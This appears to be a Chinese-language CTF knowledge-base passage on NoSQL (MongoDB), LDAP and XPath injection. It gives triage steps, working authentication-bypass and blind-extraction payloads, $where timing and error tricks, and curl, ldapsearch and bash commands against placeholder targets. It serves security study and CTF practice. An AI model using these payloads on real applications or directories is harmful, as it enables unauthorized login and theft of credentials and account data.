---
title: CTF Web - NoSQL / LDAP / XPath 注入
categories:
  - web
topics:
  - MongoDB 操作符注入与四类 payload
  - '$where 的 JS 上下文与时间盲注'
  - LDAP RFC 4515 过滤器注入与 AD 属性
  - XPath 谓词闭合与位置谓词
  - 与 SQL 注入的检测差异
signals:
  - '{"$ne":null} 被当成对象接受'
  - '?id[$ne]=1 结果集变化'
  - '$where 报错或延迟'
  - LDAPException / invalid filter
  - XPathException / XPST0003
  - 登录判定等于「查到文档」
  - 单引号不报错但引号报错
load_when: 目标是 MongoDB/Express/Mongoose、LDAP 目录登录或 XPath 拼接查询，出现 `$` 操作符、方括号参数名、目录服务报错，或 SQL 注入打不动但输入明显被拼进查询结构时加载。
---
# CTF Web - NoSQL / LDAP / XPath 注入

> **适用版本**：MongoDB 4.0–8.0（`$expr` 3.6+、`$function` 4.4+）、Node 驱动 3.x–6.x、Express 4.x–5.x、Mongoose 5.x–8.x；OpenLDAP 2.5–2.6、AD（Windows Server 2016–2025）；XPath 1.0（libxml2、JAXP Xalan）与 XPath 3.1（Saxon 9–12）
> **最后更新**：2026-12-14
> **覆盖**：MongoDB 四类 payload 与四种注入点、`$where` 的 JS 上下文、盲注三分法与二分/正则脚本、LDAP RFC 4515 过滤器构造与 AD 属性、XPath 谓词注入、与 SQLi 的检测差异
> **参考**：RFC 4515 / RFC 4511、MongoDB Manual、W3C XPath 1.0 与 XPath 3.1 函数规范、Microsoft Search Filter Syntax
> **边界**：`knowledge/web-mongodb-injection-deep.md` 负责 MongoDB 语义深挖（`$expr`、聚合管道、更新注入、ObjectId 类型混淆），本文只写注入面与选型；`knowledge/web-xslt-injection.md` 负责 XSLT 引擎级 `document()` 读文件、扩展函数 RCE 与 XPath 枚举脚本；SQL 侧对照 `knowledge/web-sqli.md`，参数污染细节见 `knowledge/web-http-parameter-pollution.md`。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

三类注入共同点只有一句：**输入没有被当成「值」，而是被当成了「查询结构的一部分」**。差别只在那层结构用哪种语法描述，所以 triage 的目标不是「猜数据库」，而是「确定被拼接的语法族」。

- 参数名带方括号、点号或嵌套键：`?id[$ne]=1`、`?filter[username]=x`、`?sort[$natural]=1`。
- JSON body 把对象直接交给查询层：`{"username":{"$ne":null}}`，而正常客户端只会发 `{"username":"admin"}`。
- 登录成功的判定等价于「查到 ≥ 1 条记录」，而不是「哈希比对通过」——用错误密码能进、用不存在的用户不能进，是最典型的判据。
- 报错出现目录服务词汇：`LDAPException`、`javax.naming.NamingException`、`[LDAP: error code 49 - 80090308]`、`invalid filter`、`Protocol error`。
- 报错出现 XML/XPath 词汇：`XPathException`、`Invalid expression`、`XPST0003`、`Could not evaluate XPath`、`xmlXPathEval`。
- 响应里 `Content-Type: application/xml`、导出按钮叫「导出 XML/报表」、模板目录里有 `.xsl` —— 都可能把用户输入拼进 XPath 而不是 SQL。

### 三分钟判定（按顺序打，命中即停）

1. **打一个 `'`**：SQL 与 XPath 都会语法错（500 或明确报错），MongoDB 通常 200（`'` 只是普通字符），LDAP 也多数 200（`'` 在 `assertionvalue` 里合法，不需要转义）。这一步把「SQL/XPath」与「Mongo/LDAP」分开。
2. **打 `*`**：LDAP 的 `*` 是 presence 通配，`(uid=*)` 命中所有含 `uid` 的条目；XPath 的 `*` 是节点名通配，`//*` 命中任意元素；MongoDB 里 `*` 只是普通字符，要 `$regex` 才有通配语义。三种响应形态完全不同，一次就能分开。
   再补一刀：发 `\2a`。若 `*` 命中而 `\2a` 不命中，说明**应用没做 RFC 4515 转义**，注入面成立；若两者表现一致，说明转义了或者根本不是 LDAP。
3. **把值换成对象**：JSON body 发 `{"$ne":null}`；query 发 `a[$ne]=1`；form 发 `a[$ne]=1`。结果集变大 / 直接登录成功 → 操作符注入成立。
4. **看排序与分页**：`sort=`、`order=`、`limit=`、`skip=`、`fields=` 一般直通驱动，比 `where` 更好控；`sort[$natural]=1`、`sort=password` 都是常见落点。
5. **看端口与组件**：27017（mongod）、389/636（LDAP/LDAPS）、3268/3269（全局编录）、9200（Elasticsearch）、5984（CouchDB）、8983（Solr）。

### 现象与推断

| 观察 | 含义 | 下一步 |
| --- | --- | --- |
| `{"$ne":null}` 返回多条 / 直接登录 | 整个对象进了查询文档 | 试 `$regex` 前缀盲注 |
| `?id=1&id=2` 只返回第一条 | 后端取最后一个值，未解析数组 | 换 `id[]=1&id[]=2` 或 JSON body |
| `?id=1&id=2` 返回两条 | 驱动把数组当 `$in` | 可直接枚举，也可用 `$in` 猜值 |
| 报 `Cast to ObjectId failed` | 值经 `ObjectId()` 转换 | 传 24 位 hex；`$ne` 仍可能过 |
| 报 `invalid filter` / `error code 2` | LDAP 过滤器语法被打断 | 数括号，改平衡构造 |
| 登录页写入 `DC=`、`OU=`、`CN=` | 后端是 AD/LDAP 目录 | 打 `userAccountControl`、`memberOf` |
| 500 且栈里有 `XPathExpression` | 输入进了 XPath 编译 | 用 `' or 1=1 or ''='` 闭合 |
| 200 但内容为空、无报错 | 布尔/时间盲注 | 先建基线，再上脚本 |

### 判据矩阵

| 输入形态 | 期望观察 | 结论 |
| --- | --- | --- |
| `{"u":{"$gt":""}}` | 命中所有非空 u | 操作符注入成立，且允许任意字符串 |
| `{"u":{"$regex":"^a"}}` | 只有 a 开头命中 | 前缀盲注可用 |
| `{"u":{"$where":"1==1"}}` | 200 且命中 | 服务端 JS 开着 |
| `{"$where":"1==1"}` 顶层 | 报 `$where is not allowed` | JS 关闭，退 `$regex`/`$expr` |
| `u[$ne]=1` 无变化 | query 解析器没展开嵌套键 | 换 JSON body 或 form-urlencoded |
| `u=*` 命中、`u=\2a` 不命中 | 未转义 `*` | LDAP presence 注入可用 |
| `u=admin)(&` 报语法错 | 未转义括号 | 结构注入可用，开始数括号 |
| `' or 1=1 or 'a'='a` 命中的页 | XPath 谓词闭合成功 | 转 `substring()` 盲注 |

## 核心知识点

### MongoDB 四类 payload 与四种注入点

真正决定能不能打的不是 payload 长什么样，而是**值以什么类型到达驱动**。同一个 `$ne`，在 `{"u":"$ne"}` 里是字符串，在 `{"u":{"$ne":null}}` 里才是操作符。

| 类别 | 请求体 / 参数形态 | 语义 | 判据 |
| --- | --- | --- | --- |
| 登录绕过 | `{"u":{"$ne":null},"p":{"$ne":null}}`（JSON）；`u[$ne]=x&p[$ne]=x`（form/query） | 字段存在且非 null 即命中，相当于「任意非空值」 | 无效账号密码也能登录；结果从 0 条变 1 条 |
| 前缀盲注 | `{"u":"admin","p":{"$regex":"^a"}}`；`p[$regex]=^a` | 正则前缀匹配，一次判一位 | 命中页/未命中页稳定二分 |
| 服务端 JS | `{"$where":"this.u==='admin'"}`（顶层键） | 每个候选文档执行一次 JS，`this` 即文档 | 换 `1==1` 仍命中；换语法错报错 |
| 聚合表达式 | `{"$expr":{"$gt":["$p",""]}}`；`{"$expr":{"$eq":[{"$substrBytes":["$p",0,1]},"a"]}}` | 在查询里做字段间比较/子串 | 不依赖正则即可前缀判定 |

四个注入点（决定 payload 怎么塞）：

1. **JSON body 直通**：`User.findOne(req.body)` 或 `User.find({u: req.body.u})`。整个对象变成条件，能塞任意操作符；这是最好打的一种。
2. **query string 嵌套键**：Express 4 默认 `query parser: 'extended'`（qs），`?a[$ne]=1` 解析成 `{a: {$ne: "1"}}`，直接可用；Express 5 把默认值改成 `simple`（`querystring`），`[$ne]` 不再展开，必须显式 `app.set('query parser','extended')` 才能打。Express 4 与 5 的这处差异是 2024 年之后最常见的「payload 没反应」原因。
3. **PHP 数组参数**：`u[$ne]=1` 在 `parse_str` 下变成 `['$ne' => '1']`，`json_encode` 后就是 `{"$ne":"1"}`；PHP 的 `mongodb` 扩展接收 BSON，键名里的 `$` 不会被过滤。
4. **`$expr` 顶层**：即使 `$where` 被关、键名被白名单，只要查询允许 `$expr`，就能用聚合表达式做比较（3.6+）。

两个容易踩的语义细节：

- `{p: {$ne: null}}` 是特例，要求**字段存在且非 null**；而 `{p: {$ne: ""}}` 会把「缺这个字段」的文档也算命中。判断「字段是否存在」要用 `$exists`，不要靠 `$ne: ""`。
- `{"$gt": ""}` 只命中字符串类型；字段是数字时要用 `{"$gt": 0}` 或 `{"$gt": -1}`，否则一条都不命中，容易被误判成「注入失败」。

### `$where` 的 JS 上下文、`this` 与时间原语

`$where` 接收**字符串**（BSON type 2）或 **JavaScript Code**（BSON type 13）；带作用域的 JS（type 15）自 4.2.1 起弃用，现在不再支持。字符串里既可以写表达式，也可以写完整函数体。

- **执行模型**：对集合里**每个候选文档**执行一次，`this`（或 `obj`）绑定当前文档。不能用索引，全表扫，所以慢查询本身就是信号。
- **`this` 上能拿到什么**：字段名与值。字符串字段在 JS 里是 string，`this.p[0]`、`this.p.length` 可用；ObjectId 不是 string，要比对先 `.toString()`（得 24 位 hex）；嵌套文档用 `this.a.b`。
- **结构泄露**：`Object.keys(this)` 直接给字段名数组，`Object.keys(this).length` 给字段数，`this.hasOwnProperty('flag')` 判存在。这比 `$exists` 逐个猜快得多。
- **判定 JS 是否开启**：发顶层 `{"$where":"1==1"}`。命中 → 开；报 `$where is not allowed` / `disabled` → `mongod --noscripting` 或 `security.javascriptEnabled:false` 关掉了。注意 MongoDB 8.0 把 `$where` 标为 deprecated（**标注，不是移除**），能否用仍然只看 `javascriptEnabled`。
- **`sleep` 不保证存在**：`sleep()` 是 mongo shell 侧的 helper，mongod 内嵌 JS 引擎不一定暴露。判定方法是先发 `{"$where":"sleep(1) || true"}`，若 500 且报 `ReferenceError: sleep is not defined`，就走忙等：

```javascript
// 写法 1：函数体（服务端接受完整函数字符串）
{"$where": "function(){ var t = Date.now(); while (Date.now() - t < 1500) {} return true; }"}

// 写法 2：条件触发延时，只有命中才慢
{"$where": "function(){ if (this.p.charCodeAt(0) > 96) { var t = Date.now(); while (Date.now() - t < 1500) {} } return true; }"}
```

`Date` 在服务端 JS 里可用，`Date.now()` 是最稳的计时源。要点：延时是**按文档累加**的——命中 N 条就慢 N 倍，所以先用 `{"$where":"true"}` 量一次基线，再看延迟是不是「条数 × 设定值」，这本身就是判据。

- **报错带值**：`throw` 会让整个查询失败，错误信息会原样回到应用日志/响应里。`{"$where":"if(this.p){throw new Error(this.p)}; true"}` 是报错注入的最短路径；同样的思路可以 `throw Object.keys(this).join(',')` 一次吐字段名。

### 盲注三分法：布尔、时间、报错

| 通道 | 前提 | payload 形态 | 判据 | 每字符成本 |
| --- | --- | --- | --- | --- |
| 布尔 | 有可区分的两种响应（状态码/长度/关键字） | `{"p":{"$regex":"^ab"}}`、`{"$expr":{...}}` | 命中页出现「登录成功」或结果数 > 0 | 字符集大小 C，前缀法平均 C/2 |
| 时间 | `$where` 可用（JS 开） | `$where` + `sleep` 或 `Date.now()` 忙等 | 响应时间差 > 阈值 | 同上，但每次要等固定延时 |
| 报错 | 错误信息回显到响应/日志 | `$where` throw、`$expr` 类型不匹配 | 错误文本里带出被比较的值 | 1 次/位，最快 |

**二分 vs 正则前缀**是两条独立的路，选哪条看「一字符要几次请求」：

- 正则前缀：`^a`、`^ab`、`^abc`……一次只加一个字符，确认一个字符要遍历字符集（平均 C/2 次）。优点是脚本简单、判据稳定；缺点是对二进制/随机串（hash、UUID）代价高。
- 二分：把字符码点区间对半砍，`charCodeAt(i) > 64` 之类，每字符 `log2(C) ≈ 7` 次。二进制串、base64 串一律走这条。
- 还有一个省请求的写法：用 `$regex` 的字符类一次判一类（`^[0-9a-f]`），命中即缩小范围，再在类内迭代，相当于「批量的二分」。

时间通道和布尔通道的判据要分开建立：先量 10 次正常请求的 P50/P95，再把阈值定在 P95 + 300ms 以上，否则一次 GC 就会把结论带偏。报错通道最省事，只要应用把 `MongoError` 的 message 打到响应里（很多 CTF 题故意这么写），就能一个请求拿一位。

### LDAP 过滤器注入：RFC 4515 语法与括号账

过滤器的字符串表示由 RFC 4515 定义，是**前缀记法**：

```text
filter      = LPAREN filtercomp RPAREN
filtercomp  = and / or / not / item
and         = AMPERSAND filterlist        ; &
or          = VERTBAR filterlist          ; |
not         = EXCLAMATION filter          ; !
item        = simple / present / substring / extensible
simple      = attr filtertype assertionvalue
present     = attr EQUALS ASTERISK        ; (attr=*)
substring   = attr EQUALS [initial] any [final]
valueencoding = 0*(normal / escaped)
escaped     = ESC HEX HEX
```

关键点：`normal` 集合**排除**了 NUL、`(`、`)`、`*`、`\` 五个字节，所以这五个字符必须写成 `\HH`：`(` → `\28`、`)` → `\29`、`*` → `\2a`、`\` → `\5c`、NUL → `\00`（十六进制大小写都合法，`\2A` 等价）。非 ASCII 按 UTF-8 的**每个字节**转义，例如 `ä` 是 `\c3\a4`。

应用侧常见的三种错误实现，决定了能打哪种：

| 实现 | 现象 | 能做什么 |
| --- | --- | --- |
| 完全不转义 | `*` 直接生效 | presence 通配（`(uid=*)`），直接登录绕过 |
| 只转义 `*`、漏 `(`/`)` | `*` 变 `\2a`，括号仍生效 | 结构注入：`)(` 打断 and/or，任意改写过滤器 |
| 转义全部五字符 | `*`、`(`、`)`、`\`、NUL 都变 `\HH` | 注入死路，转打 bind/DN 拼接或其它参数 |
| 二次解码 | `\5c2a` 先被解成 `\2a`，再解成 `*` | 双重转义绕过 |

**`*)(|(` 这类构造的本质是「用括号提前收掉当前的 and 组，再用 `(` 开一个新的」**。模板 `(&(uid=USER)(userPassword=PASS))` 的括号账是：`(&` 开 1，`(uid=` 是平衡的一对，末尾 `))` 收 2。所以想让它整体合法，注入串的净括号必须是 0；想让它**结构断裂**（多见于宽容解析器），注入串要故意多收一个 `)`。

三个可直接抄的形态，对应三种解析器行为：

```text
# 1) 只判「用户是否存在」的模板：(uid=USER) / (|(uid=USER)(mail=USER))
USER = *
→ (uid=*)                      命中所有条目，登录逻辑若只看「查到 ≥1 条」即绕过

# 2) and 双条件模板，宽容解析器（取第一个完整过滤器，忽略尾部）
#    模板 (&(uid=USER)(userPassword=PASS))
USER = *)(uid=*))(|(uid=*
→ (&(uid=*)(uid=*))(|(uid=*)(userPassword=PASS))
   前段 (&(uid=*)(uid=*)) 是合法且恒真的过滤器；严格解析器会报 invalid filter（error code 2）

# 3) and 双条件模板，需要「平衡」改造时，用 not 把条件反掉
#    模板 (&(uid=USER)(userPassword=PASS))
USER = *)(!(userPassword=*
→ (&(uid=*)(!(userPassword=*))(userPassword=PASS))   三段并列，仍要求 PASS 正确
   结论：平衡注入在双条件 and 里救不了密码，必须打断结构或让 PASS 自身可控
```

上表第 3 条是很多人绕不出来的地方：**能闭合成合法过滤器 ≠ 能让它恒真**。双条件 `and` 模板里，对第一个值做平衡注入，只能往 `and` 里加条件，不能删掉第二个条件；要让整体为真，要么打断结构（依赖解析器宽容度），要么密码位置也可控，要么利用 substring 把「密码比较」变成自己可控的形态。

LDAP 错误码是很好用的判据：`error code 49`（invalidCredentials，凭据错但语法对）、`error code 2`（protocolError，过滤器语法被打断）、`error code 32`（noSuchObject，base DN 写错）、`error code 34`（invalidDNSyntax）、`error code 50`（insufficientAccessRights，绑定成功但没权限读）。**把 2 和 49 区分开，就等于拿到了「括号对不对」的反馈通道**，可以直接二分括号。

### LDAP 盲注判定与 AD 属性

盲注的前提是有两种可区分结果：登录成功/失败、页面长度差异、跳转与否、报错与否。常见模板与构造：

```text
# 模板 (&(uid=USER)(userPassword=PASS))，PASS 填错
# A. 只改 USER，让过滤器变成「uid 存在 且 密码前缀命中」（依赖尾部被忽略）
USER = *)(userPassword=a*

# B. 已知用户名，测其密码/属性前缀（需要模板只剩一个可控条件）
USER = admin)(|(userPassword=a*
    这样构造后，第二个条件被并进 or，前缀命中即整体为真

# C. 属主是 AD 时，改测可读属性而不是密码
USER = admin)(|(description=flag*
```

盲注脚本的三条实践规则：

1. **先定基线**：`USER=admin` 与 `USER=adminx` 各打 10 次，记录状态码、长度、跳转，确认差异稳定再写循环。
2. **前缀一定要带 `*`**：LDAP 的 substring 语法是 `(attr=a*)`，`*` 是通配；漏掉就变成等值比较，一位都猜不出来。
3. **一位猜不出就换属性**：`userPassword` 在 OpenLDAP 里常是 `{SSHA}` 哈希（前 6 字符固定，猜它没意义），在 AD 里 `unicodePwd` 根本不可读。AD 环境应该去打 `description`、`info`、`sAMAccountName`、`memberOf`、`objectSid`。

AD 特有的属性与匹配规则（这些是 CTF 里区分「真 AD」和「OpenLDAP」的分水岭）：

| 属性 / OID | 含义 | 注入价值 |
| --- | --- | --- |
| `userAccountControl` | 账户标志位（bitmask） | `0x0002`=ACCOUNTDISABLE、`0x0010`=LOCKOUT、`0x0020`=PASSWD_NOTREQD、`0x0200`=NORMAL_ACCOUNT、`0x10000`=DONT_EXPIRE_PASSWD |
| `1.2.840.113556.1.4.803` | LDAP_MATCHING_RULE_BIT_AND | `(userAccountControl:1.2.840.113556.1.4.803:=2)` 精确筛「已禁用」；`:=512` 筛普通账户 |
| `1.2.840.113556.1.4.1941` | LDAP_MATCHING_RULE_IN_CHAIN | 递归判组成员，`(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,...)` |
| `memberOf` | 反向链接属性 | 直接读出组名，比盲注快 |
| `sAMAccountName` / `userPrincipalName` | 登录名 | 登录接口的过滤字段通常是它 |
| `objectSid` / `sIDHistory` | SID（二进制） | 提权排查（SID History 里藏 Domain Admin） |
| `adminCount` | 值为 1 表示受保护管理员 | `(adminCount=1)` 一条过滤器筛出全部高权限账户 |

两个 AD 侧的高频坑：`objectClass=user` 会**连计算机账户一起命中**（computer 继承自 user），要过滤人得用 `(&(objectCategory=person)(objectClass=user))`；`memberOf` 是构造属性，某些实现不允许在过滤器里用，打之前先用 `ldapsearch` 试一条。

认证语义也要分清：**用过滤器 search 出条目再比对密码**（可注入）、**用 DN + 密码做 simple bind**（不可注入，但可打 DN 拼接）、**search 后拿 DN 再 bind**（注入只能换用户，密码还得对）。只有第一种能靠过滤器注入直接绕过。

### XPath 谓词闭合、位置谓词与布尔化

XPath 1.0 的谓词写在方括号里，常见模板是 `//users/user[username='U' and password='P']`，应用用 `count(result) > 0` 判定登录。

闭合的第一原则是**优先级**：XPath 1.0 里 `or` 的优先级低于 `and`。所以注入 `' or '1'='1` 得到的是

```text
[username='' or '1'='1' and password='P']
= (username='') or ('1'='1' and password='P')      ← and 先算，密码错就整体假
```

这就是「抄 SQL 的 `' or '1'='1` 打不动 XPath」的原因。正确写法是把尾部条件一起吃掉：

```text
' or 1=1 or ''='        →  (username='') or (1=1) or (''='' and password='P')   → 真
' or 1=1 or 'a'='a      →  (username='') or (1=1) or ('a'='a' and password='P') → 真
```

XPath 1.0 **没有注释语法**（没有 `--`、没有 `#`），所以要靠 `or ''='` 这种「恒真尾巴」中和剩余条件，而不是靠注释截断。这是与 SQL 注入最本质的语法差异之一。

位置谓词是 XPath 独有的取数手段：

| 写法 | 语义 | 备注 |
| --- | --- | --- |
| `/users/user[1]` | **每个** `users` 下的第一个 `user` | 不是全局第一个 |
| `(//user)[1]` | 全局第一个 `user` | 括号改变求值顺序，盲注取记录时用它 |
| `//user[position()=2]` | 第二个 | 谓词里可用 `position()` |
| `//user[last()]` | 最后一个 | 配合 `count()` 可判总数 |
| `//user[position()>1]` | 第 2 条起 | 在 URL 里 `>` 要编码成 `%3E`，在 XML 属性里要写 `&gt;` |

盲注的布尔化全靠 XPath 函数：

```text
' or string-length((//user)[1]/password)=32 or ''='
' or substring((//user)[1]/password,1,1)='a' or ''='
' or contains((//user)[1]/password,'flag') or ''='
' or count(//user)>5 or ''='
' or name((//*)[1])='users' or ''='          # 探结构
' or translate(substring(...),'ABCDEF','abcdef')='a' or ''='   # 大小写不敏感比较
```

报错侧：未闭合的 `'` 让 `XPathExpression.compile()` 抛异常（500）；语法合法但无结果则是 200 空列表。XPath 2.0/3.1 引擎（Saxon）会抛带错误码的异常，`XPST0003` 是静态语法错，`FODC0002` 是 `doc()` 取资源失败——后者说明 `doc()` 可用，能进一步读文件或 SSRF（细节见 `knowledge/web-xslt-injection.md`）。XPath 2.0 还多了 `matches()`、`ends-with()`、`lower-case()`、`string-join()`，正则能力比 1.0 的 `substring` 强一个量级。

### 与 SQL 注入的检测差异

| 维度 | SQLi | NoSQL（MongoDB） | LDAP | XPath |
| --- | --- | --- | --- | --- |
| 注入点形态 | 字符串拼接、数字位、`ORDER BY`/`LIMIT` | 值类型可升格为对象；键名可带 `$` | 过滤器字符串拼接 | 谓词字符串拼接 |
| 单引号反应 | 必报语法错 | 多半 200（普通字符） | 多半 200（合法 assertionvalue） | 必报语法错 |
| 类型系统 | 强（隐式转换有规则） | 弱（BSON 类型多，`$gt` 只比同类型） | 无（一切皆字符串/字节） | 中（节点集 vs 字符串 vs 数字） |
| 闭合符号 | `'`、`"`、`)`、注释 `--`/`#` | 无闭合概念，靠「值→对象」升格 | `)` 与 `(`，无注释 | `'`、`"`、`]`，**无注释** |
| 报错文本 | `SQL syntax`、`ORA-`、`XPATH` 无关 | `MongoError`、`CastError`、`BSONTypeError`、`E11000` | `LDAPException`、`error code 49/2` | `XPathException`、`XPST0003` |
| 时间侧信道 | `SLEEP()`/`pg_sleep()`/`WAITFOR` 内置 | 无内置 `sleep`，靠 `$where` 忙等或重量查询 | 无内置延时，只能用「慢过滤器」`(attr=*)` 扫全库 | 无内置延时，只能构造昂贵谓词 |
| 布尔判据 | 真假页面 | 结果条数 / 登录成功 | 绑定成功 / 条目数 | 节点集非空 |
| 参数污染 | `id=1&id=2` 取第一个或最后一个 | 数组→`$in`，对象→操作符 | 重复参数拼接成多个过滤器项 | 重复参数可能拼成 `and` |
| 外带/写文件 | `INTO OUTFILE`、`xp_cmdshell` | `$out`/`$merge` 落集合，`$where` 里无文件 API | 无（除非叠加 JNDI） | `doc()` 读、XSLT 扩展函数写 |
| 典型失手点 | WAF 拦关键字 | 以为 `$where` 一定可用 | 以为转义了就不能打 | 照抄 SQL 的 `or 1=1--` |

一条经验：**SQLi 的肌肉记忆在这里几乎全是错的**。`--` 注释不存在于 XPath 与 LDAP；`$ne` 不是 `<>`；`*` 在 LDAP 里是通配而在 Mongo 里是普通字符；「报错必是语法问题」也不成立——Mongo 的很多注入失败是「类型不匹配导致 0 命中」，静默无声。

### 时效性：当前版本窗口与失效分层

| 分档 | 项目 | 版本 / 年份锚点 | 现状与判据 |
| --- | --- | --- | --- |
| 仍然成立 | 操作符注入（`$ne`/`$gt`/`$exists`） | MongoDB 3.6–8.0，Node 驱动 3.x–6.x（2023–2026） | 只要 body 直通 `find()` 就成立；判据是结果条数变化 |
| 仍然成立 | `$regex` 前缀盲注 | MongoDB 2.x–8.0（长期） | `^` 不能省；被 `escapeRegExp` 时退 `$where` 下标 |
| 仍然成立 | XPath 1.0 谓词闭合 | libxml2 / JAXP / .NET 全系（长期） | `' or 1=1 or ''='` 仍是最短路径 |
| 条件可用 | `$where` 服务端 JS | 4.4+ 默认开启；`--noscripting` 关闭（2024 前后仍常见） | 8.0 起标 deprecated 但未移除，能否用只看 `javascriptEnabled` |
| 条件可用 | `$expr`（3.6+）与 `$function`（4.4+） | 2018 / 2020 引入 | `$expr` 不依赖 JS；`$function` 需要 JS 开启 |
| 条件可用 | AD 位测试与链式匹配规则 | `1.2.840.113556.1.4.803` / `.1941`（长期稳定） | 只看服务端是否放行该 OID 与属性 |
| 窗口收窄 | `?a[$ne]=1` 走 query string | Express 4 默认 `extended`；Express 5（2024 发布）默认改 `simple` | 5.x 必须显式 `query parser: 'extended'`，否则不展开 |
| 窗口收窄 | 对象注入被框架拦截 | Mongoose 6+（2021）提供 `sanitizeFilter`；5.x 无 | 命中特征是「值被包成 `$eq`」，`{"$ne":null}` 退化成字面量比较 |
| 已失效 | `db.eval()` 直接执行任意 JS | 3.0 弃用，4.2 移除（2019） | 拿到连接也不能靠它 RCE |
| 已失效 | 带作用域 JS（BSON type 15）在 `$where` / `$function` | 4.2.1 起弃用，后续不支持 | 报 `unsupported BSON type` |
| 已失效 | 匿名 bind + 全量枚举 | AD 自 Windows Server 2003 起逐步收紧（2020s 默认受限） | 先测匿名 bind，失败就必须有凭据 |
| 仅历史题 | `$where` 里的 `this.constructor.constructor(...)` 沙箱逃逸 | 老版本 mongod 的 mozjs 环境 | 现代版本已封，别在这上面耗时间 |

## 攻击链与解题流程

### Step 1：钉死后端语法族与注入点

**目的**：在写任何脚本前确定「哪一层在拼接」——Mongo 操作符、LDAP 过滤器还是 XPath 谓词——以及哪个参数进入了该层。
**命令**

```bash
T=http://target
# 单引号：SQL/XPath 报错，Mongo/LDAP 多半 200
curl -s -o /dev/null -w 'quote:%{http_code}\n' "$T/login?u=admin'"
# 星号：LDAP presence / XPath 节点通配 / Mongo 字面量
curl -s -o /dev/null -w 'star:%{http_code} %{size_download}\n' "$T/login?u=*"
# RFC 4515 转义对照：若 * 命中而 \2a 不命中，说明没转义
curl -s -o /dev/null -w 'esc:%{http_code} %{size_download}\n' "$T/login?u=\\2a"
# 对象升格（JSON body）
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"u":{"$ne":null},"p":{"$ne":null}}' "$T/api/login"
# 数组 vs 标量（判断 qs 是否展开）
curl -s "$T/api/user?id=1&id=2" | grep -c '"id"'
# 报错指纹
curl -s "$T/login?u=admin'" | head -c 300
```

**失败分支**
- 全部同一响应：把入口换到 form-urlencoded（`u[$ne]=1`）或 JSON body；再不行看 `sort`/`limit`/`filter` 这些「骨架参数」。
- `*` 与 `\2a` 表现一致且无 LDAP 报错：不是 LDAP，转 Mongo 或 XPath 分支。
- 报 `Cast to ObjectId failed`：值在进查询前被 `ObjectId()` 包了，改用 24 位 hex，或只在 `$ne` 上做认证绕过。
- 报 `invalid filter`：LDAP 已确认，直接进 Step 2 的括号账。

### Step 2：认证绕过（三路各一次）

**目的**：用最小代价拿到一个已登录会话，后面才有更多接口可打。
**命令**

```bash
# MongoDB：任意非空用户名 + 非空密码
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' http://T/api/login
# MongoDB：已知用户名，密码位置用 $gt 空串
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$gt":""}}' http://T/api/login

# LDAP：presence 通配（模板是单条件时直接过）
curl -s "http://T/login?u=*&p=x"
# LDAP：结构断裂（宽容解析器）
curl -s -G "http://T/login" --data-urlencode "u=*)(uid=*))(|(uid=*" --data-urlencode "p=x"

# XPath：吃掉尾部 and 条件
curl -s -G "http://T/login" --data-urlencode "u=' or 1=1 or ''='" --data-urlencode "p=x"
```

**失败分支**
- Mongo 返回 400 参数校验：字段被 schema 白名单化，转打「搜索/导出/分页」接口，那里往往还是裸查询。
- Mongo 密码走 `bcrypt.compare`（先查用户再比对）：`$ne` 无效，改打注册/改密/找回路径，或找 `$where` 入口做盲注。
- LDAP 直接 `error code 2`：括号不对，按 Step 1 的模板重算净括号；`error code 49` 说明语法对了但条件不成立，说明注入点在密码位置而不是用户名位置。
- XPath 仍 500：闭合符是双引号而不是单引号，把 `'` 换成 `"` 重试。

### Step 3：结构与字段枚举

**目的**：拿到字段名/属性名，才能写出针对性的盲注条件；这一步省下来的时间远多于它花掉的。
**命令**

```javascript
// MongoDB：$where 可用时，一次请求拿字段名
{"$where": "Object.keys(this).join(',') === 'x'"}      // 报错注入版本见下
{"$where": "if(Object.keys(this).length>2){throw new Error(Object.keys(this).join(','))}; true"}
// 退化版本：逐个猜
{"password": {"$exists": true}}
{"$where": "this.password.length === 32"}
```

```bash
# LDAP：先确认 base DN 与可读属性（有凭据时最快）
ldapsearch -x -H ldap://T:389 -D 'CN=user,DC=corp,DC=local' -w 'pass' \
  -b 'DC=corp,DC=local' -s sub '(objectClass=user)' sAMAccountName memberOf userAccountControl
# 无凭据：匿名 rootDSE
ldapsearch -x -H ldap://T:389 -b '' -s base '(objectClass=*)' namingContexts
# XPath：用 name()/count() 探结构
curl -s -G "http://T/search" --data-urlencode "q=' or name((//*)[1])='users' or ''='"
curl -s -G "http://T/search" --data-urlencode "q=' or count(//*)>5 or ''='"
```

**失败分支**
- `$where` 被禁：只能用 `$exists` + 候选字典（`password`/`passwd`/`pwd`/`hash`/`flag`）逐个试，一次一请求。
- `Object.keys` 报错说 `not a function`：该版本 `this` 是 BSON 包装对象，改用 `this.hasOwnProperty('x')`。
- LDAP 匿名 bind 被拒（`error code 48`/`50`）：必须有凭据，转去打登录接口的注入。
- XPath 的 `name()` 返回空：引擎在 XPath 2.0 下对空序列敏感，加 `string()` 包一层再比。

### Step 4：取数——二分与正则两套脚本

**目的**：在无回显条件下逐字符拖出目标字段。
**命令**

```bash
# 正则前缀法：一位一位加（适合可打印 ASCII，hex 串改用二分）
for c in a b c 1 2 3; do
  printf '%s ' "$c"
  curl -s -o /dev/null -w '%{size_download}\n' -G \
    --data-urlencode "username=admin" --data-urlencode "password[\$regex]=^$c" \
    "http://T/api/user"
done
```

```python
# 二分法：charCodeAt 对半砍，每字符约 7 次请求（完整脚本见「工具与脚本模板」）
# 判据：this.p.charCodeAt(0) > mid
```

**失败分支**
- 每个字符都「命中」：`$regex` 被当成包含匹配（`^` 被过滤），改用 `$where` 下标比较。
- 二分总是收敛到 `0x20`/`0x7f` 边界：字段不是字符串（是数字或 ObjectId），先 `$type` 确认类型。
- 请求太慢被限速：先用 `^$`（空串）打一次确认基线，再按 `0-9a-f` 顺序试（大概率是 hex）；把连接复用（`requests.Session`）能省一个数量级的握手时间。
- 结果抖动：同一请求发 3 次取众数，阈值用 P95 而不是单次。

### Step 5：时间与报错通道兜底

